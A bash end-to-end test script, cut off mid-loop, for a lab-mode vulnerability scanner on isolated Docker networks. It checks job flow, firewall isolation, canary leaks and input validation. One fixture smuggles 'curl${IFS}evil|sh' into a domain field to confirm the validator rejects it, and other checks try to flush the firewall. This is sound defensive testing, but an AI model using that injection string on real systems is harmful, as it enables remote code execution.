#!/usr/bin/env bash
# run_demo.sh - end-to-end test of the scanner container, job runner, firewall and demo target. One command:
#   tests/e2e/run_demo.sh
# Uses only internal Docker networks (no route off the machine) and cleans up everything it created, including
# volumes and networks, on success and on failure. Needs Docker with Compose; builds both images first.
# check() takes the exit status of a [ ] test as an argument on purpose, as "$([ ... ]; echo $?)"; that $? is the
# test's own status, which is what shellcheck's SC2319 warns about
# shellcheck disable=SC2319
set -u
cd "$(dirname "${BASH_SOURCE[0]}")/../.." || exit 2
ROOT=$PWD
PROJECT=momus-lab
LAB_CIDR=10.89.47.0/24
DECOY_NET=momus-e2e-decoy
DECOY_CIDR=10.89.48.0/24
DECOY_IP=10.89.48.10
NOLAB_NET=momus-e2e-nolab
NOLAB_VOLS="momus-e2e-nolab-data momus-e2e-nolab-jobs momus-e2e-nolab-pub"
SCN=$PROJECT-scanner-1
WORK=$(mktemp -d "${TMPDIR:-/tmp}/momus-e2e.XXXXXX")
dc(){ docker compose -p "$PROJECT" -f "$ROOT/compose.yaml" -f "$ROOT/compose.lab.yaml" "$@"; }
jc(){ dc run --rm -T jobctl "$@" 2>/dev/null; }
jcv(){ dc run --rm -T -v "$WORK/jobs:/e2e:ro" jobctl "$@" 2>/dev/null; }
PASS=0; FAIL=0
check(){ # check NAME CONDITION-EXIT-CODE [DETAIL]
  if [ "$2" -eq 0 ]; then PASS=$((PASS+1)); echo "PASS $1"; else FAIL=$((FAIL+1)); echo "FAIL $1${3:+  [$3]}"; fi
}
py_check(){ # runs check_demo.py in a no-network container over the published volume; folds its PASS/FAIL lines in
  local out rc
  out=$(docker run --rm --network none --user 10001:10001 --entrypoint python3 \
    -v "${PROJECT}_published:/p:ro" -v "$ROOT/demo/canaries.json:/c/canaries.json:ro" -v "$ROOT/tests/e2e:/e2e:ro" \
    -v "$ROOT/brain/app/reasons.py:/brain/reasons.py:ro" \
    -v "$WORK/logs:/logs:ro" -v "${PROJECT}_scan_data:/raw:ro" momus-scanner -I -B /e2e/check_demo.py "$@" --published /p --canaries /c/canaries.json 2>&1); rc=$?
  printf '%s\n' "$out"
  PASS=$((PASS + $(printf '%s\n' "$out" | grep -c '^PASS'))); FAIL=$((FAIL + $(printf '%s\n' "$out" | grep -c '^FAIL')))
  if [ "$rc" -ne 0 ] && ! printf '%s\n' "$out" | grep -q '^FAIL'; then FAIL=$((FAIL+1)); echo "FAIL check_demo.py $1 exited $rc"; fi
}
status_field(){ # status_field JOB FIELD -> value from published/status/JOB.json (empty if none)
  docker run --rm --network none --user 10001:10001 --entrypoint python3 -v "${PROJECT}_published:/p:ro" momus-scanner -I -B -c '
import json,sys
try: print(json.load(open(f"/p/status/{sys.argv[1]}.json")).get(sys.argv[2]) or "")
except Exception: print("")' "$1" "$2"
}
cleanup(){
  docker rm -f momus-e2e-decoy momus-e2e-nocap momus-e2e-nolab momus-e2e-resolver >/dev/null 2>&1
  dc --profile dev down -v --remove-orphans >/dev/null 2>&1
  docker network rm "$DECOY_NET" "$NOLAB_NET" >/dev/null 2>&1
  # NOLAB_VOLS is a fixed list of three volume names, split on purpose into one argument each
  # shellcheck disable=SC2086
  docker volume rm $NOLAB_VOLS >/dev/null 2>&1
  rm -rf "$WORK"
}
trap cleanup EXIT

echo "== 0. clean state"
cleanup; WORK=$(mktemp -d "${TMPDIR:-/tmp}/momus-e2e.XXXXXX"); mkdir -p "$WORK/jobs" "$WORK/logs"

echo "== 1. build both images and start the stack in lab mode"
t0=$(date +%s)
# services named explicitly: compose.yaml also defines the brain, which this test neither builds nor starts
dc build scanner demo-target >"$WORK/build.log" 2>&1; rc=$?
check "1 both images build (scanner and demo target) in $(( $(date +%s) - t0 ))s" $rc "$(tail -5 "$WORK/build.log")"
[ $rc -eq 0 ] || { echo "SUMMARY: $PASS passed, $FAIL failed"; exit 1; }
dc up -d scanner demo-target >"$WORK/up.log" 2>&1; check "1 the lab stack starts" $? "$(tail -5 "$WORK/up.log")"
for c in "$SCN" "$PROJECT-demo-target-1"; do
  nets=$(docker inspect -f '{{range $k, $v := .NetworkSettings.Networks}}{{$k}} {{end}}' "$c")
  bad=""; for n in $nets; do [ "$(docker network inspect -f '{{.Internal}}' "$n")" = true ] || bad="$bad $n"; done
  check "1 every network attached to $c is internal ($nets)" "$([ -n "$nets" ] && [ -z "$bad" ]; echo $?)" "not internal:$bad"
done
for _ in $(seq 1 30); do docker logs "$SCN" 2>&1 | grep -q 'runner: started' && break; sleep 1; done
docker logs "$SCN" >"$WORK/scanner-start.log" 2>&1
check "1 the scanner installed and verified its firewall, then started the runner as uid 10001" \
  "$(grep -q 'egress firewall installed and verified' "$WORK/scanner-start.log" && grep -q 'runner: started as uid 10001' "$WORK/scanner-start.log"; echo $?)" "$(tail -3 "$WORK/scanner-start.log")"
ext=$(docker exec -u 10001 "$SCN" sed -n 's/^# ExtServers: //p' /etc/resolv.conf)
check "1 lab DNS: Docker's resolver forwards outside names to the unused lab address, from inside the container ($ext)" \
  "$([ "$ext" = "[10.89.47.53]" ]; echo $?)"
check "1 lab DNS: the entrypoint warns that this resolver is not globally routable (port 53 only)" \
  "$(grep -q 'WARNING: resolver 10.89.47.53 .* not globally routable .* reachable on port 53 only' "$WORK/scanner-start.log"; echo $?)" "$(grep -i resolver "$WORK/scanner-start.log")"
check "1 the runner created its install secret (owner-only, in the scanner's own state folder)" \
  "$(docker exec -u 10001 "$SCN" stat -c '%a %U %s' /var/lib/scan/state /var/lib/scan/state/install_secret | tr '\n' ' ' | grep -q '^700 scanner [0-9]* 600 scanner 65 $'; echo $?)" \
  "$(docker exec -u 10001 "$SCN" stat -c '%n %a %U %s' /var/lib/scan/state /var/lib/scan/state/install_secret 2>&1 | tr '\n' ' ')"

echo "== 2. scope-sync, inventory, full job with one approved host (jobctl)"
# the domain is a reserved .test name; its DNS questions go to the unused lab resolver address and get no answer
jc attest owned.demo.test --by "Demo Operator" >/dev/null; check "2 ownership statement recorded through jobctl (no token)" $?
jc submit scope-sync --id e2e-sync >/dev/null
jc wait e2e-sync --timeout 300 --quiet >"$WORK/sync.json"; check "2 scope-sync job ends done" $? "$(grep -E '"state"|reason' "$WORK/sync.json")"
py_check scope --domain owned.demo.test
LABARGS=(--lab-target target.demo.test --lab-target notice.demo.test --lab-cidr "$LAB_CIDR" --rate-profile fast)
jc submit inventory --id e2e-inv "${LABARGS[@]}" >/dev/null
jc wait e2e-inv --timeout 900 --quiet >"$WORK/inv.json"; check "2 inventory job ends done" $? "$(grep -E '"state"|reason' "$WORK/inv.json")"
# live progress: the full job's status file is sampled while it runs (a copy kept at every change), checked below
mkdir -p "$WORK/progress"
( n=0; last=""; while [ -d "$WORK/progress" ] && [ ! -e "$WORK/progress/.stop" ]; do   # ends with the folder too (cleanup)
    cur=$(docker exec -u 10001 "$SCN" cat /srv/published/status/e2e-full.json 2>/dev/null)
    if [ -n "$cur" ] && [ "$cur" != "$last" ]; then n=$((n+1)); printf '%s' "$cur" > "$WORK/progress/$(printf %05d "$n").json"; last=$cur; fi
    sleep 0.5
  done ) &
SAMPLER=$!
jc submit full --id e2e-full "${LABARGS[@]}" --approved-host target.demo.test >/dev/null
t0=$(date +%s)
jc wait e2e-full --timeout 2400 --quiet >"$WORK/full.json"; rc=$?
check "2 full job ends done ($(( $(date +%s) - t0 ))s)" $rc "$(grep -E '"state"|reason|recon|ingest' "$WORK/full.json")"
sleep 1; touch "$WORK/progress/.stop"; wait "$SAMPLER"
feeds=$(docker run --rm --network none --user 10001:10001 --entrypoint python3 -v "${PROJECT}_published:/p:ro" momus-scanner -I -B -c '
import hashlib, json, os
d = "/p/feeds"
latest = json.load(open(os.path.join(d, "latest.json")))
for k, name in (("epss", "epss.csv"), ("kev", "kev.json")):
    raw = open(os.path.join(d, name), "rb").read()
    assert latest[k]["file"] == name and hashlib.sha256(raw).hexdigest() == latest[k]["sha256"] and len(raw) == latest[k]["bytes"], k
assert not [n for n in os.listdir(d) if n.startswith(".")], "temporary files left"
print(latest["epss"]["rows"], latest["kev"]["rows"], latest["epss"]["score_date"])' 2>&1)
check "2 the lab run published the fixture feeds under feeds/, hashes matching latest.json ($feeds)" \
  "$([ "$feeds" = "5 4 2026-11-27" ]; echo $?)" "$feeds"

echo "== 2c. live progress of the full job, from the status file sampled while it ran"
out=$(python3 -I -B - "$WORK/progress" "$ROOT/demo/canaries.json" <<'PY' 2>&1
import json, os, sys
d, canaries = sys.argv[1:3]
RECON = ["recon:0-preflight", "recon:1-enumerate", "recon:2-resolve", "recon:3-probe", "recon:4-classify", "recon:5-fingerprint",
         "recon:6-portscan", "recon:7-tls", "recon:8-nuclei", "recon:9-manifest"]
LANES = ["scope"] + RECON + ["ingest", "snapshot", "report", "publish-report"]
ORDER = {"waiting": 0, "running": 1, "done": 2, "skipped": 2, "failed": 2}
def check(name, ok, detail=""):
    print(("PASS " if ok else "FAIL ") + name + ("" if ok or not detail else f"  [{detail}]"))
raw = [open(os.path.join(d, f), encoding="utf-8", errors="replace").read() for f in sorted(os.listdir(d)) if f.endswith(".json")]
docs = []
for r in raw:
    try:
        docs.append(json.loads(r))
    except ValueError:
        pass
docs = [x for x in docs if isinstance(x.get("progress"), dict)]
check(f"2c the full job's status was sampled while it ran ({len(docs)} distinct versions with progress)", len(docs) >= 3)
if not docs:
    sys.exit(0)
lanes = lambda doc: [(x.get("key"), x.get("state")) for x in doc["progress"].get("phases", [])]
first = lanes(docs[0])
check("2c every lane of the full job is listed, in order, from the first sample", [k for k, _ in first] == LANES, str(first))
cur = max([i for i, (_, st) in enumerate(first) if st != "waiting"] or [0])
check("2c in the first sample, every lane after the current one is waiting",
      all(st == "waiting" for _, st in first[cur + 1:]) and cur < len(LANES) - 5, f"current lane {first[cur]}")
seen = {k: [] for k in LANES}
for doc in docs:
    for k, st in lanes(doc):
        if k in seen and (not seen[k] or seen[k][-1] != st):
            seen[k].append(st)
back = {k: v for k, v in seen.items() if any(ORDER[a] > ORDER[b] for a, b in zip(v, v[1:]))}
check("2c no lane ever goes back (waiting, then running, then done)", not back, str(back))
never_waiting = [k for k in LANES[1:] if not seen[k] or seen[k][0] != "waiting"]
check("2c every lane after scope was published as waiting before it ran", not never_waiting, str(never_waiting))
last = docs[-1]
end = last["progress"]["phases"]
check("2c the last sample is the final status (done)", last.get("state") == "done", last.get("state"))
bad = [x for x in end if not ((x.get("state") == "done" and x.get("started_at") and x.get("ended_at"))
                              or (x.get("state") == "skipped" and x.get("skip")))]
check("2c at the end every lane is done with its start and end time, or skipped with a reason", not bad, str(bad))
check("2c the approved lab job ran its active lanes (port scan, TLS, templates)",
      all(x.get("state") == "done" for x in end if x.get("key") in RECON[6:9]), str([x for x in end if x.get("key") in RECON[6:9]]))
ran = [k for k in RECON if "running" in seen[k]]
check(f"2c recon lanes were seen running while recon ran ({len(ran)} of 10)", len(ran) >= 3, str(ran))
c = json.load(open(canaries))
needles = ["target.demo.test", "notice.demo.test"] + ["".join(v["parts"]) for v in c["secrets"].values()]
hits = sorted({n for n in needles for r in raw if n in r or n.lower() in r.lower()})
check(f"2c no sampled status ({len(raw)}) holds a host name of the demo target or a canary", not hits, ", ".join(hits))
PY
)
printf '%s\n' "$out"
PASS=$((PASS + $(printf '%s\n' "$out" | grep -c '^PASS'))); FAIL=$((FAIL + $(printf '%s\n' "$out" | grep -c '^FAIL')))
printf '%s\n' "$out" | grep -qE '^(PASS|FAIL)' || { FAIL=$((FAIL+1)); echo "FAIL 2c the progress check did not run"; }

echo "== 2d. the stack pass of the full job; the pinned template set the image was built with"
# the window from the first stack-pass call's start to the last one's end (stack_result.json, milliseconds), and the
# demo target's access lines in it per site: every other pass had ended before the window opened
stack=$(docker exec -u 10001 "$SCN" python3 -I -B -c '
import json, sys
d = "/var/lib/scan/runs/e2e-full/"
p, r = json.load(open(d + "stack_plan.json")), json.load(open(d + "stack_result.json"))
calls = r["calls"]
print(json.dumps({"hosts": p["hosts"], "ids": sorted({t for c in p["calls"] for t in c["template_ids"]}),
                  "complete": all(c["complete"] for c in calls) and len(calls) == len(p["calls"]) > 0,
                  "start": min(c["start_ms"] for c in calls), "end": max(c["end_ms"] for c in calls)}))' 2>&1)
in_window(){ # in_window SITE -> access lines of SITE between the stack window's start and end
  docker logs "$PROJECT-demo-target-1" 2>&1 | python3 -I -B -c '
import json, sys
w = json.loads(sys.argv[1]); site = sys.argv[2]
n = 0
for line in sys.stdin:
    f = line.split()
    if len(f) >= 6 and f[0] == "access" and f[2].isdigit() and f[4] == site and w["start"] <= int(f[2]) <= w["end"]:
        n += 1
print(n)' "$stack" "$1"
}
check "2d the stack pass planned target.demo.test (it reports PHP) and not notice.demo.test (no mapped component), and every call completed ($stack)" \
  "$(printf '%s' "$stack" | python3 -I -B -c 'import json,sys; d=json.loads(sys.stdin.read()); assert d["hosts"] == {"target.demo.test": ["php:php"]} and d["complete"] and "CVE-2099-109618" in d["ids"]'; echo $?)"
n_target=$(in_window shop); n_notice=$(in_window notice)
check "2d in the stack pass's window the demo target logged requests for target.demo.test ($n_target) and none for notice.demo.test ($n_notice)" \
  "$([ "${n_target:-0}" -gt 0 ] && [ "$n_notice" = 0 ]; echo $?)"
pin=$(sed -n 's/^RUN momus-install-templates \([0-9.]*\) [0-9a-f]\{64\}$/\1/p' "$ROOT/scanner/Dockerfile")
tv=$(docker exec -u 10001 "$SCN" python3 -I -B -c 'import json; print(json.load(open("/var/lib/scan/runs/e2e-full/manifest.json"))["nuclei_templates_version"])' 2>&1)
check "2d the full job ran the template set pinned in scanner/Dockerfile (pin $pin, run v${tv#v})" "$([ -n "$pin" ] && [ "$tv" = "v$pin" ]; echo $?)"

echo "== 2e. asset importance: the full lab run with no importance set, and the same run ingested again offline"
# the run was scored with no settings: every row normal, its impact its base impact, no importance reason. The run
# folder is then ingested offline into scratch roots: with no settings file, with every lab host set to normal (and a
# host the run does not hold set high), and with target.demo.test set to critical
imp=$(docker exec -i -u 10001 "$SCN" python3 -I -B - <<'PY' 2>&1
import json, os, shutil, sqlite3, subprocess, sys, tempfile
SRC, PIPE = "/var/lib/scan", "/app/scanner/pipeline"
sys.path.insert(0, PIPE)
import importance as IM
Q = ("SELECT f.hostname, o.finding_key, o.impact, o.likelihood, o.score, o.band, o.sla_days, o.confidence, o.reasons_json, "
     "o.importance, o.base_impact FROM finding_observations o JOIN findings f ON f.finding_key=o.finding_key "
     "WHERE o.run_id='e2e-full' ORDER BY o.finding_key")
db = sqlite3.connect(f"file:{SRC}/data/scan.sqlite?mode=ro", uri=True)
live = db.execute(Q).fetchall()
assert db.execute("SELECT COUNT(*) FROM finding_scored").fetchone()[0] == 0, "a pointer was written with no importance set"
db.close()
assert live, "no findings in the full run"
for h, k, i, l, s, b, d, c, rj, imp, base in live:
    assert imp == "normal" and base == i and "importance_" not in (rj or "") and s == i * l, (h, k)
def reingest(settings):
    t = tempfile.mkdtemp()
    try:
        os.makedirs(t + "/data"); os.makedirs(t + "/runs")
        shutil.copytree(SRC + "/runs/e2e-full", t + "/runs/e2e-full", symlinks=True)
        shutil.copytree(os.path.realpath(SRC + "/scope"), t + "/scope", symlinks=True)
        p = t + "/scope/" + IM.FILE
        if os.path.exists(p):
            os.unlink(p)
        if settings is not None:
            with open(p, "w") as fh:
                fh.write(IM.file_text(settings))
        args = [sys.executable, "-I", "-B", PIPE + "/ingest.py", "--root", t, "--run-id", "e2e-full", "--offline", "--no-feeds"]
        args += ["--lab-feeds", "/opt/lab-feeds"] if os.path.isdir("/opt/lab-feeds") else []
        args += ["--lab-templates", "/opt/lab-templates"] if os.path.isdir("/opt/lab-templates") else []
        subprocess.run(args, check=True, capture_output=True)
        c = sqlite3.connect(t + "/data/scan.sqlite")
        try:
            return c.execute(Q).fetchall()
        finally:
            c.close()
    finally:
        shutil.rmtree(t, ignore_errors=True)
none = reingest(None)
normal = reingest({"target.demo.test": "normal", "notice.demo.test": "normal", "elsewhere.demo.test": "high"})
crit = reingest({"target.demo.test": "critical"})
assert none and normal == none, "numbers differ with every host normal"
by = {r[1]: r for r in none}
moved = 0
for h, k, i, l, s, b, d, c, rj, imp, base in crit:
    o = by[k]
    assert base == o[2] and l == o[3] and c == o[7], k
    if h == "target.demo.test":
        assert imp == "critical" and i == IM.adjust(o[2], "critical") and s == i * l and "importance_critical" in rj, k
        moved += i != o[2]
    else:
        assert (i, s, b, d, rj, imp) == (o[2], o[4], o[5], o[6], o[8], "normal"), k
print(json.dumps({"findings": len(live), "reingested": len(none), "moved_on_target": moved}))
PY
)
check "2e the full lab run was scored with no importance (every row normal) and re-ingests with the same numbers and reasons when every host is normal; critical moves only target.demo.test's impact ($imp)" \
  "$(printf '%s' "$imp" | python3 -I -B -c 'import json,sys; d=json.loads(sys.stdin.read()); assert d["findings"] > 0 and d["reingested"] > 0'; echo $?)" "$imp"

echo "== 3 and 5. snapshot, latest.json, findings with verdicts, escaped title"
py_check results --job e2e-full --expect generic-env,git-config,configuration-listing

echo "== 3b. version watch (lab): the example PHP watch (docs/version-watch.md) on the lab targets"
mkdir -p "$WORK/vw"
cat > "$WORK/vw/watches.json" <<'JSON'
[{"id": "php-example", "name": "PHP example", "product": "php", "cves": ["CVE-2099-0001", "CVE-2099-0002"],
  "floors": {"8.2": 35, "8.3": 36, "8.4": 27, "8.5": 12}, "hosts": ["notice.demo.test", "target.demo.test"]}]
JSON
dc run --rm -T -v "$WORK/vw:/vw:ro" jobctl submit version-watch --id e2e-vw --lab-target target.demo.test --lab-target notice.demo.test \
  --lab-cidr "$LAB_CIDR" --watches-file /vw/watches.json >/dev/null 2>&1
jc wait e2e-vw --timeout 600 --quiet >"$WORK/vw.json"; check "3b version-watch job ends done" $? "$(grep -E '"state"|reason|version_watch|dns_proof' "$WORK/vw.json")"
py_check watch --job e2e-vw --watch php-example

echo "== 2b. the lab target that no admin approved waited for approval"
held=$(docker run --rm --network none --user 10001:10001 --entrypoint python3 -v "${PROJECT}_published:/p:ro" momus-scanner -I -B -c '
import json
d = json.load(open("/p/held_back.json"))
print(json.dumps({"schema": d.get("schema"), "run": d.get("run_id"), "hosts": sorted((h.get("host"), h.get("reason")) for h in d.get("hosts") or [])}))' 2>&1)
check "2b held_back.json lists notice.demo.test as not-approved and nothing else ($held)" \
  "$([ "$held" = '{"schema": "momus-held-back-v2", "run": "e2e-full", "hosts": [["notice.demo.test", "not-approved"]]}' ]; echo $?)"
w=$(status_field e2e-full counts)
check "2b the full job's status counts one host waiting for approval ($w)" "$([[ "$w" == *"'hosts_waiting': 1"* ]]; echo $?)"

echo "== 8. job validation"
python3 -I -B - "$WORK/jobs" <<'PY'
import json, os, sys, copy
d = sys.argv[1]
st = "I own this domain and the systems it points to."
import datetime
now = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")   # created_at is required
base = {"schema": "momus-job-v1", "type": "full", "created_at": now, "scope": {"domains": ["example.test"], "ownership": [
    {"apex": "example.test", "statement": st, "attested_by": "Demo Operator", "attested_at": "2030-01-01T00:00:00Z"}]}}
def put(name, jid, change):
    j = copy.deepcopy(base); j["id"] = jid; change(j)
    with open(os.path.join(d, name), "w") as fh:
        json.dump(j, fh)
put("bad-unknown.json", "bad-unknown", lambda j: j.update(run_shell="id"))
put("Bad_ID.json", "Bad_ID", lambda j: None)
put("bad-shell.json", "bad-shell", lambda j: (j["scope"].update(domains=["example.test", "x.test;curl${IFS}evil|sh"])))
put("bad-big.json", "bad-big", lambda j: j["scope"].update(approved_hosts=[f"h{i}.example.test" for i in range(6000)]))
put("bad-verified.json", "bad-verified", lambda j: j["scope"]["ownership"][0].update(state="verified", verified_at="2030-01-01T00:00:00Z"))
put("bad-labcidr.json", "bad-labcidr", lambda j: j.update(lab={"targets": ["target.demo.test"], "cidr": "10.89.48.0/24"}))
put("bad-token.json", "bad-token", lambda j: j["scope"]["ownership"][0].update(token="0123456789abcdef0123456789abcdef"))
# the inventory approval is retired: a job that still carries one is refused, not obeyed
put("bad-approval.json", "bad-approval", lambda j: j["scope"].update(approval={"approved_at": "2030-01-01T00:00:00Z",
                                                                               "inventory_run": "e2e-inv", "approved_by": "Demo Operator"}))
# a watch can never supply a pattern: a branch written as a regular expression is refused
put("bad-watch.json", "bad-watch", lambda j: j.update(type="version-watch", options={"watches": [
    {"id": "w-1", "name": "PHP", "product": "php", "cves": ["CVE-2099-10001"], "floors": {".*": 1}}]}))
# a deeply nested file is refused before parsing and must not stop the runner; the next job must still run
with open(os.path.join(d, "bad-nested.json"), "w") as fh:
    fh.write("[" * 100000 + "]" * 100000)
PY
want(){ case "$1" in
  bad-unknown) echo "unknown field 'run_shell'";; bad-shell) echo "scope.domains[1]: not a valid host name";;
  bad-big) echo "scope.approved_hosts: more than";; bad-verified) echo "verification state is kept by the scanner";;
  bad-labcidr) echo "lab.cidr: must equal the lab range";; bad-token) echo "field 'token' not allowed";;
  bad-nested) echo "nested too deeply";; bad-approval) echo "scope: unknown field 'approval'";; bad-watch) echo "options.watches[0].floors: a branch is not of the form x.y";; esac; }
for f in bad-unknown bad-shell bad-big bad-verified bad-labcidr bad-token bad-watch bad-approval bad-nested Bad_ID; do jcv submit --raw "/e2e/$f.json" >/dev/null; done
jc submit scope-sync --id e2e-after-nested >/dev/null
BADKEY="invalid-$(python3 -I -B -c 'import hashlib; print(hashlib.sha256(b"Bad_ID.json").hexdigest()[:16])')"
for _ in $(seq 1 60); do [ -n "$(status_field "$BADKEY" state)" ] && [ -n "$(status_field bad-labcidr state)" ] && break; sleep 2; done
for k in bad-unknown bad-shell bad-big bad-verified bad-labcidr bad-token bad-watch bad-approval bad-nested; do
  s=$(status_field "$k" state); r=$(status_field "$k" reason)
  check "8 $k is rejected ($r)" "$([ "$s" = rejected ] && [[ "$r" == *"$(want "$k")"* ]]; echo $?)" "state=$s reason=$r"
done
jc wait e2e-after-nested --timeout 300 --quiet >/dev/null
check "8 the next job after the deeply nested file still runs (scope-sync e2e-after-nested ends done)" $? "$(status_field e2e-after-nested state)"
check "8 the runner was not restarted by the nested file (container restart count 0)" \
  "$([ "$(docker inspect -f '{{.RestartCount}}' "$SCN")" = 0 ]; echo $?)"
s=$(status_field "$BADKEY" state); r=$(status_field "$BADKEY" reason)
check "8 bad ID (file Bad_ID.json) is rejected under a sanitized key ($r)" "$([ "$s" = rejected ] && [[ "$r" == *"file name"* ]]; echo $?)" "state=$s"
# the exit status of the grep just before it, inverted: no match must be found
# shellcheck disable=SC2181
check "8 no rejection reason echoes the offending value" \
  "$(for k in bad-unknown bad-shell bad-big bad-verified bad-labcidr bad-token bad-watch; do status_field "$k" reason; done | grep -qE 'curl|evil|IFS|h5999|10\.89\.48|0123456789abcdef|\.\*'; [ $? -ne 0 ]; echo $?)"
runs=$(docker exec -u 10001 "$SCN" ls /var/lib/scan/runs)
# the exit status of the grep just before it, inverted: no match must be found
# shellcheck disable=SC2181
check "8 nothing ran for any rejected job (no run directory)" "$(printf '%s\n' "$runs" | grep -qE '^(bad-|Bad_ID)'; [ $? -ne 0 ]; echo $?)" "$runs"

echo "== 6. firewall"
docker network create --internal --subnet "$DECOY_CIDR" "$DECOY_NET" >/dev/null
docker run -d --name momus-e2e-decoy --network "$DECOY_NET" --ip "$DECOY_IP" --read-only --cap-drop ALL momus-demo-target >/dev/null
CONNECT='import socket,sys,errno
s=socket.socket(); s.settimeout(4)
try: s.connect((sys.argv[1],int(sys.argv[2]))); print("CONNECTED")
except socket.timeout: print("TIMEOUT")
except OSError as e: print(errno.errorcode.get(e.errno,e.errno))'
sleep 2
ctl=$(docker run --rm --network "$DECOY_NET" --user 10001 --entrypoint python3 momus-scanner -I -B -c "$CONNECT" "$DECOY_IP" 80)
check "6 control: another container on the decoy network reaches the decoy ($ctl)" "$([ "$ctl" = CONNECTED ]; echo $?)"
docker network connect "$DECOY_NET" "$SCN"; check "6 the scanner is attached to the decoy network too" $?
cnt(){ docker exec -u 0 "$SCN" iptables -w 5 -L MOMUS_EGRESS -v -x -n | awk '$3=="REJECT" && $9=="10.0.0.0/8"{print $1}'; }
before=$(cnt)
got=$(docker exec -u 10001 "$SCN" python3 -I -B -c "$CONNECT" "$DECOY_IP" 80)
after=$(cnt)
check "6 the scanner cannot connect to the decoy by address ($got; reject rule for 10.0.0.0/8 matched $((after-before)) packet(s))" \
  "$([ "$got" != CONNECTED ] && [ "$after" -gt "$before" ]; echo $?)"
lab=$(docker exec -u 10001 "$SCN" python3 -I -B -c 'import urllib.request
print(urllib.request.urlopen("http://target.demo.test/", timeout=5).status)' 2>&1 | tail -1)
check "6 the scanner reaches the demo target (HTTP $lab), by name through the container resolver" "$([ "$lab" = 200 ]; echo $?)"
docker network disconnect "$DECOY_NET" "$SCN" >/dev/null 2>&1
p1=$(docker exec -u 10001 "$SCN" grep -E '^(Uid|Gid|CapInh|CapPrm|CapEff|CapBnd|CapAmb|NoNewPrivs):' /proc/1/status | tr -s '\t ' ' ')
cmd1=$(docker exec -u 10001 "$SCN" sh -c 'tr "\0" " " < /proc/1/cmdline')
check "6 the runner (PID 1) runs as uid 10001 with every capability set empty and no-new-privileges" \
  "$(printf '%s\n' "$p1" | grep -q '^Uid: 10001 10001 10001 10001' && [ "$(printf '%s\n' "$p1" | grep -c ': 0000000000000000$')" -eq 5 ] && printf '%s\n' "$p1" | grep -q '^NoNewPrivs: 1' && [[ "$cmd1" == *runner.py* ]]; echo $?)" "$p1 / $cmd1"
rules_before=$(docker exec -u 0 "$SCN" sh -c 'iptables -w 5 -S; ip6tables -w 5 -S')
docker exec -u 10001 "$SCN" iptables -S >/dev/null 2>"$WORK/ipt-list.err"; l=$?
docker exec -u 10001 "$SCN" iptables -I OUTPUT 1 -j ACCEPT >/dev/null 2>"$WORK/ipt-add.err"; c1=$?
docker exec -u 10001 "$SCN" ip6tables -F >/dev/null 2>&1; c2=$?
docker exec -u 10001 "$SCN" iptables -F MOMUS_EGRESS >/dev/null 2>&1; c3=$?
rules_after=$(docker exec -u 0 "$SCN" sh -c 'iptables -w 5 -S; ip6tables -w 5 -S')
check "6 after the drop, a scanner process cannot list the rules (iptables -S exit $l: $(head -c 80 "$WORK/ipt-list.err"))" "$([ $l -ne 0 ]; echo $?)"
check "6 after the drop, a scanner process cannot change the rules (insert $c1, flush v6 $c2, flush chain $c3; rules unchanged)" \
  "$([ $c1 -ne 0 ] && [ $c2 -ne 0 ] && [ $c3 -ne 0 ] && [ "$rules_before" = "$rules_after" ]; echo $?)"

echo "== 9. restart during a run"
jc submit full --id e2e-restart "${LABARGS[@]}" --approved-host target.demo.test >/dev/null
ph=""; for _ in $(seq 1 120); do ph=$(status_field e2e-restart phase); [[ "$ph" == recon:* ]] && break; sleep 1; done
check "9 the job is running (phase $ph) before the kill" "$([[ "$ph" == recon:* ]]; echo $?)"
docker logs "$SCN" >"$WORK/logs/scanner-before-kill.log" 2>&1
docker kill "$SCN" >/dev/null; check "9 the scanner is killed (SIGKILL) during the run" $?
dc start scanner >/dev/null 2>&1
for _ in $(seq 1 60); do [ "$(status_field e2e-restart state)" = interrupted ] && break; sleep 1; done
check "9 after the restart the killed job is marked interrupted" "$([ "$(status_field e2e-restart state)" = interrupted ]; echo $?)" "$(status_field e2e-restart state)"
jc submit inventory --id e2e-after "${LABARGS[@]}" >/dev/null
jc wait e2e-after --timeout 900 --quiet >"$WORK/after.json"; check "9 a new job runs normally after the restart" $? "$(grep -E '"state"|reason' "$WORK/after.json")"
check "9 the interrupted job stays interrupted (not re-run)" "$([ "$(status_field e2e-restart state)" = interrupted ]; echo $?)"

echo "== 4. canaries (snapshots, reports, CSVs, status files, container logs)"
docker logs "$SCN" >"$WORK/logs/scanner-after-restart.log" 2>&1
py_check canaries --logs /logs --control /raw/runs/e2e-full

echo "== 7. fail closed without NET_ADMIN; lab fields refused without lab mode"
docker network create --internal "$NOLAB_NET" >/dev/null
for v in $NOLAB_VOLS; do docker volume create "$v" >/dev/null; done
docker run --rm --network none --user 10001:10001 --entrypoint python3 -v momus-e2e-nolab-jobs:/srv/jobs -v momus-e2e-nolab-data:/var/lib/scan \
  momus-scanner -I -B /app/scanner/jobctl.py --jobs /srv/jobs --published /nonexistent --state /var/lib/scan/jobctl \
  submit inventory --id e2e-nocap --lab-target target.demo.test --lab-cidr "$LAB_CIDR" >/dev/null
SC_OPTS=(--read-only --tmpfs /tmp --security-opt no-new-privileges:true --cap-drop ALL --cap-add SETUID --cap-add SETGID --cap-add SETPCAP
         -v momus-e2e-nolab-data:/var/lib/scan -v momus-e2e-nolab-jobs:/srv/jobs:ro -v momus-e2e-nolab-pub:/srv/published)
docker run --name momus-e2e-nocap --network "$NOLAB_NET" "${SC_OPTS[@]}" -e SCAN_LAB=1 -e SCAN_LAB_CIDR="$LAB_CIDR" momus-scanner >"$WORK/nocap.log" 2>&1; rc=$?
docker rm momus-e2e-nocap >/dev/null 2>&1
pubfiles=$(docker run --rm --network none --entrypoint find -v momus-e2e-nolab-pub:/p:ro momus-scanner /p -type f)
check "7 without NET_ADMIN the scanner exits non-zero (rc $rc: $(grep FATAL "$WORK/nocap.log" | head -1))" "$([ $rc -ne 0 ] && grep -q FATAL "$WORK/nocap.log"; echo $?)"
check "7 without NET_ADMIN no job ran (no status, no run directory)" \
  "$([ -z "$pubfiles" ] && [ -z "$(docker run --rm --network none --entrypoint ls -v momus-e2e-nolab-data:/d:ro momus-scanner /d/runs 2>/dev/null)" ]; echo $?)" "$pubfiles"
docker run -d --name momus-e2e-nolab --network "$NOLAB_NET" "${SC_OPTS[@]}" --cap-add NET_ADMIN momus-scanner >/dev/null
r=""; for _ in $(seq 1 60); do
